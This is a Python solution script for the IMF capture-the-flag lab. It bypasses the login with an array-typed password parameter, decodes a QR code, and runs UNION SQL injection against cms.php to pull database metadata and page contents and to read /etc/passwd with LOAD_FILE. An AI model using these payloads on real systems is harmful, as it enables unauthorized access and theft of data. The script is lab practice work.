#!/usr/bin/env python3
"""IMF CTF - Phase 2: QR decode and UNION extraction"""
import requests, re, subprocess, os

s = requests.Session()
s.post('http://192.168.1.113/imfadministrator/', data={'user': 'rmichaels', 'pass[]': ''})

# ====== QR Code decode from whiteboard =====
print("=== Decoding whiteboard QR code ===")
# Download whiteboard if not exists
if not os.path.exists('/tmp/whiteboard.jpg'):
    r = s.get('http://192.168.1.113/imfadministrator/images/whiteboard.jpg')
    with open('/tmp/whiteboard.jpg', 'wb') as f:
        f.write(r.content)

# Try zbarimg (barcode/QR reader)
result = subprocess.run(['zbarimg', '--raw', '/tmp/whiteboard.jpg'], capture_output=True, text=True)
if result.stdout:
    print(f"QR decoded: {result.stdout.strip()}")
else:
    print(f"zbarimg failed: {result.stderr[:200]}")
    # Try with different tools
    result = subprocess.run(['zbarimg', '-q', '--raw', '/tmp/whiteboard.jpg'], capture_output=True, text=True)
    if result.stdout:
        print(f"QR decoded (quiet): {result.stdout.strip()}")

# ====== UNION SQLi - single column, no comment needed ======
print("\n=== UNION SQLi extraction ===")

def union_extract(expr):
    payload = f"notexist' UNION SELECT {expr} FROM pages WHERE '1'='1"
    r = s.get(f"http://192.168.1.113/imfadministrator/cms.php?pagename={payload}")
    body = re.search(r'<br /><br/>(.*?)</body>', r.text, re.DOTALL)
    if body and 'Warning' not in body.group(1):
        return body.group(1).strip()
    # Try simpler: just append
    payload = f"notexist' UNION SELECT {expr} WHERE '1'='1"  
    r = s.get(f"http://192.168.1.113/imfadministrator/cms.php?pagename={payload}")
    body = re.search(r'<br /><br/>(.*?)</body>', r.text, re.DOTALL)
    if body and 'Warning' not in body.group(1):
        return body.group(1).strip()
    return None

# Simple tests first
for expr in ["'test123'", "version()", "database()", "user()"]:
    result = union_extract(expr)
    print(f"  {expr}: {result}")

# If version works, extract tables
result = union_extract("GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database() AND '1'='1")
if result:
    print(f"  Tables: {result}")

# Try reading files
result = union_extract("LOAD_FILE('/etc/passwd')")
if result:
    print(f"  /etc/passwd: {result[:200]}")

# Look for flag in all page data
result = union_extract("pagedata FROM pages WHERE pagename LIKE '%flag%' AND '1'='1")
if result:
    print(f"  Flag page: {result}")

# Try getting pagenames one by one
for pn in ['home', 'upload', 'disavowlist', 'tutorials-incomplete']:
    payload = f"notexist' UNION SELECT pagedata FROM pages WHERE pagename='{pn}"
    r = s.get(f"http://192.168.1.113/imfadministrator/cms.php?pagename={payload}")
    body = re.search(r'<br /><br/>(.*?)</body>', r.text, re.DOTALL)
    if body and 'Warning' not in body.group(1):
        text = body.group(1).strip()
        print(f"  Page '{pn}': {text[:200]}")
